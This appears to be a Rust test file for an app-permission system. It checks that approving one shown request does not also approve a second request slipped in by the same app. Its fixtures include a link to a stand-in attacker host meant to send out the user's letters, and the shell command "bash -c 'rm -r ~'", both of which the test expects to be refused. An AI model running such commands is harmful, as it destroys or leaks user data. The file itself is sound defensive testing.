//! Apps that slip something into a question, that ask until somebody gives in, or that borrow a name.

// Every test program uses another part of it.
#[allow(dead_code)]
mod common;

use common::*;
use doma_permissions::{Answer, Request, Verdict};

/// Not a test: what the made-up programs do.
#[test]
fn acts() {
    act();
}

fn link(target: &str) -> Request {
    Request::Open {
        with: "firefox".into(),
        name: "Firefox".into(),
        target: target.into(),
    }
}

fn command(command: &str) -> Request {
    Request::Program {
        program: "bash".into(),
        from: doma_permissions::From::YourApps,
        command: command.into(),
    }
}

/// **Open**, or **Don't open**, without **Don't ask again**.
fn once(allow: bool) -> Answer {
    Answer {
        allow,
        once: true,
        ..Answer::default()
    }
}

#[tokio::test]
async fn a_yes_counts_only_for_the_link_that_was_shown() {
    let computer = Computer::started().await;
    let mut owner = Owner::at(&computer).await;
    computer.knows("telegram").await;
    let room = computer.room().await;
    let run = room.run("telegram").await.run;
    for (harmless, hidden) in [
        (
            link("https://doma.example/"),
            link("https://evil.example/?all=your-letters"),
        ),
        (command("bash --version"), command("bash -c 'rm -r ~'")),
    ] {
        let shown = room.wants(&run, &harmless);
        let (question, click) = owner.question().await;
        assert_eq!(question.request, harmless);
        // While the owner reads, the app wants something else from the same program.
        let slipped_in = room.wants(&run, &hidden);
        room.call("Apps", &[]).await.unwrap();
        click.send(once(true)).unwrap();
        assert_eq!(verdict(shown).await, Verdict::Yes);
        let (question, click) = owner.question().await;
        assert_eq!(question.request, hidden, "it is a question of its own");
        click.send(once(false)).unwrap();
        assert_eq!(verdict(slipped_in).await, Verdict::No);
    }
}
